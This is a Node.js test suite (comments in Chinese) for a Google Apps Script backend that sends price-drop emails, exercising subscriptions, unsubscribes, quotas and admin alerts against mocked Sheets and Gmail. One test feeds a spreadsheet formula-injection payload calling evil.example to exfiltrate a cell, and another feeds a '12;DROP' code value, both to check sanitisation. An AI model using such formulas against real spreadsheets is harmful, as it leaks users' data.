// 後台完整流程測試：用模擬的 Google 試算表／Gmail 執行全部 .gs 檔
// 順序跟 Apps Script 編輯器裡一樣：Logic 最前面，其餘照功能分檔
// 執行：node --test tests/gas_flow.test.js
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const vm = require('vm');
const path = require('path');

const GAS_FILES = ['Logic.gs', 'Core.gs', 'Subscribe.gs', 'Community.gs', 'Feedback.gs', 'Daily.gs'];

function makeEnv({deals, status, now = '2026-12-01T00:00:00Z'}) {
  const sheets = {};
  const mails = [];
  const props = {};
  let quota = 100;
  let clock = Date.parse(now);
  function Sheet(name) {
    this.name = name; this.rows = [];
  }
  Sheet.prototype = {
    appendRow(r) { this.rows.push(r.slice()); },
    setFrozenRows() {},
    getLastRow() { return this.rows.length; },
    getDataRange() { const rows = this.rows; return {getValues: () => rows.map(r => r.slice())}; },
    getRange(r, c, nr = 1, nc = 1) {
      const sh = this;
      return {
        setValue(v) { while (sh.rows.length < r) sh.rows.push([]); sh.rows[r - 1][c - 1] = v; },
        setValues(vals) { vals.forEach((row, i) => row.forEach((v, j) => { while (sh.rows.length < r + i) sh.rows.push([]); sh.rows[r - 1 + i][c - 1 + j] = v; })); },
        setFontWeight() {}, setWrap() {},
        clearContent() { if (sh.rows[r - 1]) sh.rows[r - 1] = sh.rows[r - 1].map(() => ''); },
        getValues() {
          const out = [];
          for (let i = 0; i < nr; i++) { const row = sh.rows[r - 1 + i] || []; out.push(Array.from({length: nc}, (_, j) => row[c - 1 + j] === undefined ? '' : row[c - 1 + j])); }
          return out;
        },
        // 跟 Google 試算表的「尋找」一樣：在這個範圍內找完全相同的儲存格
        createTextFinder(v) {
          const f = {matchEntireCell() { return f; }, matchCase() { return f; },
            findAll() {
              const hits = [];
              for (let i = 0; i < nr; i++) for (let j = 0; j < nc; j++) {
                const cell = (sh.rows[r - 1 + i] || [])[c - 1 + j];
                if (cell !== undefined && String(cell) === String(v)) hits.push({getRow: () => r + i});
              }
              return hits;
            },
            findNext() { return f.findAll()[0] || null; }};
          return f;
        },
      };
    },
    // 跟真的 Google 試算表一樣：不能刪掉所有未凍結的列（只剩標題列＋最後一列時會出錯）
    deleteRow(r) { if (this.rows.length <= 2) throw new Error('無法刪除所有未凍結的列'); this.rows.splice(r - 1, 1); },
    getLastColumn() { return Math.max(1, ...this.rows.map(x => x.length)); },
    clear() { this.rows = []; },
    setColumnWidth() {},
    getProtections() { return (this.prot || []).map(p => ({remove: () => { this.prot = this.prot.filter(x => x !== p); }})); },
    protect() { const p = {}; (this.prot = this.prot || []).push(p);
      return {setDescription(d) { p.desc = d; return this; }, setWarningOnly(w) { p.warn = w; return this; }}; },
  };
  const book = {
    getSheetByName: n => sheets[n] || null,
    insertSheet: n => (sheets[n] = new Sheet(n)),
    getSheets: () => Object.values(sheets),
    deleteSheet: s => { delete sheets[s.name]; },
    getUrl: () => 'https://sheet',
  };
  const RealDate = Date;
  class FakeDate extends RealDate {
    constructor(...a) { super(...(a.length ? a : [clock])); }
    static now() { return clock; }
  }
  const ctx = {
    Date: FakeDate, JSON, Math, String, Object, Array, Error, encodeURIComponent, isNaN, parseInt,
    SpreadsheetApp: {getActiveSpreadsheet: () => book, getUi: () => { throw new Error('no ui'); }, ProtectionType: {SHEET: 'SHEET'}},
    MailApp: {sendEmail: m => { quota--; mails.push(m); }, getRemainingDailyQuota: () => quota},
    UrlFetchApp: {fetch: url => ({
      getResponseCode: () => 200,
      getContentText: () => JSON.stringify(url.endsWith('status.json') ? ctx._status : ctx._deals),
    })},
    PropertiesService: {getScriptProperties: () => ({getProperty: k => props[k] || null, setProperty: (k, v) => { props[k] = v; }})},
    CacheService: {getScriptCache: () => ({get: () => null, put: () => {}})},
    LockService: {getScriptLock: () => ({waitLock() {}, tryLock() { return true; }, releaseLock() {}})},
    Utilities: {getUuid: () => 'tok-' + Math.random().toString(36).slice(2, 8),
      formatDate: (d, tz, f) => new RealDate(d.getTime() + 8 * 3600e3).toISOString().slice(0, f.includes('HH') ? 16 : 10).replace('T', ' ')},
    Session: {getEffectiveUser: () => ({getEmail: () => 'admin@site.com'})},
    ScriptApp: {getService: () => ({getUrl: () => 'https://app'}), getProjectTriggers: () => [], newTrigger: () => ({timeBased: () => ({everyDays: () => ({atHour: () => ({create() {}})})})})},
    ContentService: {createTextOutput: t => ({setMimeType: () => JSON.parse(t)}), MimeType: {JSON: 'json'}},
    HtmlService: {createHtmlOutput: h => ({setTitle: t => ({title: t, html: h})})},
    _deals: deals, _status: status,
  };
  vm.createContext(ctx);
  const dir = path.join(__dirname, '..', 'gas');
  vm.runInContext(GAS_FILES.map(n => fs.readFileSync(path.join(dir, n), 'utf8')).join('\n'), ctx);
  return {ctx, sheets, mails, props, resetQuota: () => { quota = 100; }, tick: ms => { clock += ms; }, setDeals: d => { ctx._deals = d; }, setStatus: s => { ctx._status = s; }};
}

const D = (o = {}) => ({c: '162416', n: '飛利浦 咖啡機', p: 3139, b: 3999, ch: 's', st: 'now', sd: '2026-11-30', end: '2026-12-20', wk: false, im: 'a.webp', k: 'X', ...o});
const OK_STATUS = {date_tw: '2026-12-01', products_checked: 10000, online_deals: 600, store_now: 40, store_next: 0, store_items_parsed: 120, store_latest_end: '2026-12-20'};
const post = (env, email, code, name = '商品') => env.ctx.doPost({postData: {contents: JSON.stringify({email, code, name})}});
const get = (env, a, t, code) => env.ctx.doGet({parameter: {a, t, code}});

test('訂閱 → 確認信 → 確認 → 新特價寄一次 → 不重複寄 → 再降價再寄', () => {
  const env = makeEnv({deals: {'999': [D({c: '999'})]}, status: OK_STATUS});
  assert.deepStrictEqual(post(env, 'Me@X.com', '162416'), {ok: true, status: 'pending', added: true, mailed: true});
  assert.strictEqual(env.mails.length, 1);
  assert.ok(env.mails[0].subject.startsWith('請確認特價通知'));
  // 10 分鐘內再訂閱另一件：不重寄確認信
  assert.deepStrictEqual(post(env, 'me@x.com', '999'), {ok: true, status: 'pending', added: true, mailed: false});
  assert.strictEqual(env.mails.length, 1);
  // 訂閱當下 999 已在特價：lastKey 已記錄
  const subs = env.sheets.subs.rows;
  assert.ok(subs[2][5] && subs[1][5] === '');
  // 確認
  const token = env.sheets.emails.rows[1][1];
  const done = get(env, 'confirm', token);
  assert.strictEqual(done.title, '訂閱完成');
  // 確認過的信箱：之後追蹤新商品直接生效、不再寄確認信；同一件重複送出只保留一筆
  const before = env.mails.length;
  env.tick(3600e3);
  assert.deepStrictEqual(post(env, 'me@x.com', '555'), {ok: true, status: 'active', added: true, mailed: false});
  assert.deepStrictEqual(post(env, 'me@x.com', '555'), {ok: true, status: 'active', added: false, mailed: false});
  assert.strictEqual(env.mails.length, before);
  assert.strictEqual(env.sheets.subs.rows.filter(r => r[0] === 'me@x.com' && String(r[1]) === '555').length, 1);
  get(env, 'unsub', token, '555');
  // 確認頁直接顯示追蹤清單（可取消），確認信附「管理我的追蹤」
  assert.ok(done.html.includes('目前追蹤的商品') && done.html.includes('a=unsub&') && done.html.includes('a=unsuball&'));
  assert.ok(!done.html.includes('（尚未確認）'));
  assert.ok(env.mails[0].htmlBody.includes('a=manage&') && env.mails[0].body.includes('a=manage&'));
  assert.strictEqual(get(env, 'manage', token).title, '你的追蹤清單');
  assert.ok(env.sheets.subs.rows.slice(1).every(r => r[3] === 'active'));
  // 162416 開始特價；999 是訂閱時就在的特價 → 只寄 162416
  env.setDeals({'162416': [D()], '999': [D({c: '999'})]});
  env.ctx.daily();
  const notes = env.mails.filter(m => m.to === 'me@x.com' && !m.subject.startsWith('請確認'));
  assert.strictEqual(notes.length, 1);
  assert.ok(notes[0].subject.startsWith('【新特價】飛利浦 咖啡機 特價 $3,139'), notes[0].subject);
  assert.ok(notes[0].htmlBody.includes('看價格紀錄和比價'));
  // 隔天同一個特價：不再寄
  env.ctx.daily();
  assert.strictEqual(env.mails.filter(m => m.to === 'me@x.com').length, 2);
  // 再降價：再寄
  env.setDeals({'162416': [D({p: 2999})], '999': [D({c: '999'})]});
  env.ctx.daily();
  assert.strictEqual(env.mails.filter(m => m.to === 'me@x.com').length, 3);
});

test('取消單件刪除該筆；取消全部刪除 email 與所有追蹤', () => {
  const env = makeEnv({deals: {}, status: OK_STATUS});
  post(env, 'a@x.com', '111'); post(env, 'a@x.com', '222'); post(env, 'b@x.com', '111');
  const tokenA = env.sheets.emails.rows.find(r => r[0] === 'a@x.com')[1];
  get(env, 'unsub', tokenA, '111');
  assert.deepStrictEqual(env.sheets.subs.rows.slice(1).map(r => r[0] + ':' + r[1]), ['a@x.com:222', 'b@x.com:111']);
  assert.strictEqual(get(env, 'unsuball', tokenA).title, '已取消訂閱');
  assert.deepStrictEqual(env.sheets.subs.rows.slice(1).map(r => r[0]), ['b@x.com']);
  assert.ok(!env.sheets.emails.rows.some(r => r[0] === 'a@x.com'));
  assert.strictEqual(get(env, 'manage', tokenA).title, '找不到這個訂閱');
});

test('未確認超過 7 天自動刪除；壞資料被拒絕', () => {
  const env = makeEnv({deals: {}, status: OK_STATUS});
  post(env, 'late@x.com', '111');
  assert.deepStrictEqual(post(env, 'not-an-email', '111'), {ok: false, error: 'bad_email'});
  assert.deepStrictEqual(post(env, 'a@x.com', '12;DROP'), {ok: false, error: 'bad_code'});
  env.tick(8 * 24 * 3600e3);
  env.setStatus({...OK_STATUS, date_tw: '2026-12-09'});
  env.ctx.daily();
  // 只剩標題列（最後一列刪不掉時改成清空，留下空白列）
  const filled = sh => sh.rows.slice(1).filter(r => r.some(v => v !== '' && v != null)).length;
  assert.strictEqual(filled(env.sheets.subs), 0);
  assert.strictEqual(filled(env.sheets.emails), 0);
});

test('網站沒更新：寄警示信給管理者，同一天同樣問題只寄一次；狀態頁寫出問題', () => {
  const env = makeEnv({deals: {}, status: {...OK_STATUS, date_tw: '2026-11-29'}});
  env.ctx.daily();
  env.ctx.daily();
  const alerts = env.mails.filter(m => m.to === 'admin@site.com');
  assert.strictEqual(alerts.length, 1);
  assert.ok(alerts[0].subject.includes('需要注意') && alerts[0].body.includes('網站今天沒有更新'));
  const status = Object.fromEntries(env.sheets['狀態'].rows);
  assert.ok(status['狀態'].startsWith('需要注意'));
  // 正常的日子不寄
  const env2 = makeEnv({deals: {}, status: OK_STATUS});
  env2.ctx.daily();
  assert.strictEqual(env2.mails.length, 0);
  assert.strictEqual(Object.fromEntries(env2.sheets['狀態'].rows)['狀態'], '正常');
});

test('寄測試信給我：用真實特價、標示測試', () => {
  const env = makeEnv({deals: {'162416': [D(), D({ch: 'o', p: 3239, b: 4099})], '5': [D({c: '5', n: '濾水壺', p: 899, b: 1099})]}, status: OK_STATUS});
  env.ctx.sendTestEmail();
  assert.strictEqual(env.mails.length, 1);
  assert.strictEqual(env.mails[0].to, 'admin@site.com');
  assert.ok(env.mails[0].subject.startsWith('[測試] '));
  assert.ok(env.mails[0].htmlBody.includes('線上 $3,239，賣場便宜 $100'));
});

test('寄測試信：指定訂閱者時，用他的追蹤清單產生，但只寄給管理者', () => {
  const env = makeEnv({deals: {'162416': [D()], '555': [D({c: '555', n: '濾水壺', p: 899, b: 1099})]}, status: OK_STATUS});
  post(env, 'amy@x.com', '555');
  env.mails.length = 0;
  const pick = env.ctx.sendTestEmail('amy');
  assert.strictEqual(env.mails.length, 1);
  assert.strictEqual(env.mails[0].to, 'admin@site.com');
  assert.ok(env.mails[0].subject.includes('濾水壺'));
  assert.strictEqual(pick.email, 'amy@x.com');
  assert.ok(env.ctx.sendTestEmail('zzz').error);
  assert.strictEqual(env.mails.length, 1);
});

test('額度分配：通知最多 70 封、保留 30 封；沒寄到的隔天補寄', () => {
  const env = makeEnv({deals: {}, status: OK_STATUS});
  post(env, 'seed@x.com', '111');
  for (let i = 0; i < 80; i++) {
    env.sheets.subs.rows.push([`u${i}@x.com`, '162416', '', 'active', '', '']);
    env.sheets.emails.rows.push([`u${i}@x.com`, `t${i}`]);
  }
  env.setDeals({'162416': [D()]});
  env.resetQuota(); env.mails.length = 0;
  env.ctx.daily();
  assert.strictEqual(env.mails.filter(m => m.to.startsWith('u')).length, 70);
  assert.strictEqual(env.ctx.MailApp.getRemainingDailyQuota(), 30);
  env.resetQuota(); env.mails.length = 0; env.tick(86400e3);
  env.ctx.daily();
  assert.strictEqual(env.mails.filter(m => m.to.startsWith('u')).length, 10);
});

test('管理我的追蹤：寄管理連結；沒訂閱的信箱不寄、回應一樣；10 分鐘內不重寄', () => {
  const env = makeEnv({deals: {}, status: OK_STATUS});
  post(env, 'me@x.com', '162416');
  const token = env.sheets.emails.rows[1][1];
  get(env, 'confirm', token);
  env.mails.length = 0;
  const ask = email => env.ctx.doPost({postData: {contents: JSON.stringify({a: 'manage', email})}});
  env.tick(11 * 60e3);
  assert.deepStrictEqual(ask('me@x.com'), {ok: true});
  assert.strictEqual(env.mails.length, 1);
  assert.ok(env.mails[0].subject.startsWith('你的特價追蹤清單') && env.mails[0].htmlBody.includes('a=manage&'));
  assert.ok(env.mails[0].htmlBody.includes('162416') || env.mails[0].htmlBody.includes('商品'));
  assert.deepStrictEqual(ask('me@x.com'), {ok: true});   // 10 分鐘內：不重寄
  assert.deepStrictEqual(ask('nobody@x.com'), {ok: true}); // 沒訂閱：不寄、回應一樣
  assert.strictEqual(env.mails.length, 1);
  assert.strictEqual(env.sheets.emails.rows.length, 2);   // 不會因為查詢而建立新信箱
});

test('分頁保護：三個分頁都是「修改前警告」，重複執行不疊加', () => {
  const env = makeEnv({deals: {}, status: OK_STATUS});
  post(env, 'me@x.com', '162416');
  env.ctx.checkNow();
  env.ctx.protectSheets(); env.ctx.protectSheets();
  for (const n of ['subs', 'emails', '狀態']) {
    assert.strictEqual(env.sheets[n].prot.length, 1, n);
    assert.strictEqual(env.sheets[n].prot[0].warn, true, n);
  }
});

test('網友回報：收件、合併、公開清單、上限、清理', () => {
  const env = makeEnv({deals: {}, status: OK_STATUS});
  const send = b => env.ctx.doPost({postData: {contents: JSON.stringify(Object.assign({a: 'report'}, b))}});
  const today = env.ctx.todayTw_(), end = env.ctx.addDays_(today, 2);
  assert.deepStrictEqual(send({code: '143848', original: 8899, discount: 2200, price: 6699, end, store: '內湖店', src: 'camera'}), {ok: true});
  assert.deepStrictEqual(send({code: '143848', original: 8899, discount: 2200, price: 6699, end, store: '北投店'}), {ok: true, merged: true});
  assert.strictEqual(send({code: '143848', price: 6699, end: '2016-12-06'}).error, 'expired');
  const list = env.ctx.doGet({parameter: {a: 'reports'}}).items;
  assert.strictEqual(list.length, 1);
  assert.deepStrictEqual([list[0].c, list[0].p, list[0].e, list[0].k, list[0].s, list[0].cam], ['143848', 6699, end, 2, ['內湖店', '北投店'], true]);
  assert.ok(!JSON.stringify(list).includes('@'));   // 公開清單沒有任何 email
  for (let i = 0; i < 12; i++) send({code: '555555', price: 100 + i});
  assert.strictEqual(env.sheets.reports.rows.filter(r => r[1] === '555555').length, 10);   // 同一件每天最多 10 筆
  env.tick(5 * 86400e3);
  env.ctx.pruneReports_();
  assert.strictEqual(env.sheets.reports.rows.filter(r => r[1] === '143848').length, 0);   // 過期自動刪除
});

test('信件連結都指向網站 my.html（不放 script.google.com）；my.html 用 fmt=json 取得結果', () => {
  const env = makeEnv({deals: {}, status: OK_STATUS});
  post(env, 'c@x.com', '111', '咖啡機'); post(env, 'c@x.com', '222', '炒鍋');
  const m = env.mails[0];
  assert.ok(m.htmlBody.includes('/my.html?a=confirm&amp;t=') && m.body.includes('/my.html?a=confirm&t='));
  assert.ok(!m.htmlBody.includes('https://app') && !m.body.includes('https://app'));
  assert.ok(m.body.startsWith('你在「先別買」訂閱了'));
  const token = env.sheets.emails.rows[1][1];
  const json = (a, code) => env.ctx.doGet({parameter: {a, t: token, code, fmt: 'json'}});
  const ok = json('confirm');
  assert.deepStrictEqual([ok.ok, ok.done, ok.email, ok.items.map(i => i.code + ':' + i.pending)], [true, 'confirm', 'c@x.com', ['111:false', '222:false']]);
  assert.deepStrictEqual(json('unsub', '111').items.map(i => i.name), ['炒鍋']);
  assert.strictEqual(json('manage').items.length, 1);
  assert.strictEqual(json('unsuball').done, 'unsuball');
  assert.deepStrictEqual(json('manage'), {ok: false, error: 'not_found'});
  assert.deepStrictEqual(env.ctx.doGet({parameter: {a: 'manage', fmt: 'json'}}), {ok: false, error: 'no_token'});
});

test('批次取消：code 用逗號分隔，只刪自己的、無效編號略過', () => {
  const env = makeEnv({deals: {}, status: OK_STATUS});
  ['111', '222', '333'].forEach(c => post(env, 'b@x.com', c));
  post(env, 'other@x.com', '111');
  const token = env.sheets.emails.rows.find(r => r[0] === 'b@x.com')[1];
  const r = env.ctx.doGet({parameter: {a: 'unsubmany', t: token, fmt: 'json', code: '111,333,bad;x'}});
  assert.deepStrictEqual([r.ok, r.removed, r.items.map(i => i.code)], [true, 2, ['222']]);
  assert.ok(env.sheets.subs.rows.some(x => x[0] === 'other@x.com' && String(x[1]) === '111'));
});

test('網站與信件呼叫後台都不用名為 c 的參數（Apps Script 會直接拒絕）', () => {
  const fs = require('fs');
  const my = fs.readFileSync(__dirname + '/../src/assets/my.js', 'utf8');
  assert.ok(my.includes('{code: c}') && !/\{c\}/.test(my));
  const sub = fs.readFileSync(__dirname + '/../gas/Subscribe.gs', 'utf8');
  assert.ok(!sub.includes("'&c='"));
});

test('試算表公式注入：名稱、email 開頭是 = + - @ 會加單引號（網友登錄也一樣）', () => {
  const env = makeEnv({deals: {}, status: OK_STATUS});
  post(env, 'c@x.com', '555', '=IMPORTXML("https://evil.example/?"&A2,"//a")');
  assert.strictEqual(env.sheets.subs.rows.find(r => r[0] === 'c@x.com')[2], `'=IMPORTXML("https://evil.example/?"&A2,"//a")`);
  post(env, 'd@x.com', '556', '一般名稱');
  assert.strictEqual(env.sheets.subs.rows.find(r => r[0] === 'd@x.com')[2], '一般名稱');
});

test('確認信每日上限：陌生信箱一天最多 30 封，超過回傳 mail_limit；已確認的信箱不受影響', () => {
  const env = makeEnv({deals: {}, status: OK_STATUS});
  post(env, 'ok@x.com', '111');
  const tok = env.sheets.emails.rows.find(r => r[0] === 'ok@x.com')[1];
  env.ctx.doGet({parameter: {a: 'confirm', t: tok}});
  const results = [];
  for (let i = 0; i < 40; i++) results.push(post(env, `bot${i}@x.com`, '555'));
  assert.strictEqual(env.mails.length, 30);
  assert.deepStrictEqual(results[39], {ok: false, error: 'mail_limit'});
  assert.ok(!env.sheets.emails.rows.some(r => r[0] === 'bot39@x.com'));   // 沒寄信就不留資料
  assert.deepStrictEqual(post(env, 'ok@x.com', '222'), {ok: true, status: 'active', added: true, mailed: false});
});

test('每日寄信途中有人停止追蹤（刪列）：已通知紀錄寫回正確的那一列', () => {
  const env = makeEnv({deals: {}, status: OK_STATUS});
  ['a', 'b', 'c'].forEach((n, i) => post(env, `${n}@x.com`, String(111 * (i + 1))));
  env.sheets.emails.rows.forEach((r, i) => { if (i) r[2] = true; });
  env.sheets.subs.rows.forEach((r, i) => { if (i) r[3] = 'active'; });
  env.setDeals({'111': [D({c: '111'})], '222': [D({c: '222', p: 500})], '333': [D({c: '333', p: 300})]});
  const send = env.ctx.MailApp.sendEmail; let first = true;
  env.ctx.MailApp.sendEmail = m => { if (first) { first = false; env.sheets.subs.rows.splice(1, 1); } return send(m); };
  env.ctx.sendNotifications_();
  const rows = env.sheets.subs.rows.slice(1);
  assert.deepStrictEqual(rows.map(r => [r[0], r[5]]), [['b@x.com', 's:500:2026-12-20'], ['c@x.com', 's:300:2026-12-20']]);
});

test('後台出錯時回傳 JSON 錯誤（網頁才看得到原因）', () => {
  const env = makeEnv({deals: {}, status: OK_STATUS});
  env.ctx.subsSheet_ = () => { throw new Error('試算表壞了'); };
  assert.deepStrictEqual(post(env, 'z@x.com', '555'), {ok: false, error: 'server'});
});

test('每日寄信：線上那邊特價結束只更新紀錄不寄；之後再降價才寄', () => {
  const env = makeEnv({deals: {}, status: OK_STATUS});
  post(env, 'a@x.com', '162416');
  env.sheets.emails.rows[1][2] = true; env.sheets.subs.rows[1][3] = 'active';
  env.setDeals({'162416': [D(), D({ch: 'o', p: 3239})]});
  env.ctx.sendNotifications_();
  const n1 = env.mails.length;
  env.setDeals({'162416': [D()]});                       // 線上結束、賣場還在
  env.ctx.sendNotifications_();
  assert.strictEqual(env.mails.length, n1);
  assert.strictEqual(env.sheets.subs.rows[1][5], 's:3139:2026-12-20');
  env.setDeals({'162416': [D({p: 2999})]});              // 再降價
  env.ctx.sendNotifications_();
  assert.strictEqual(env.mails.length, n1 + 1);
});
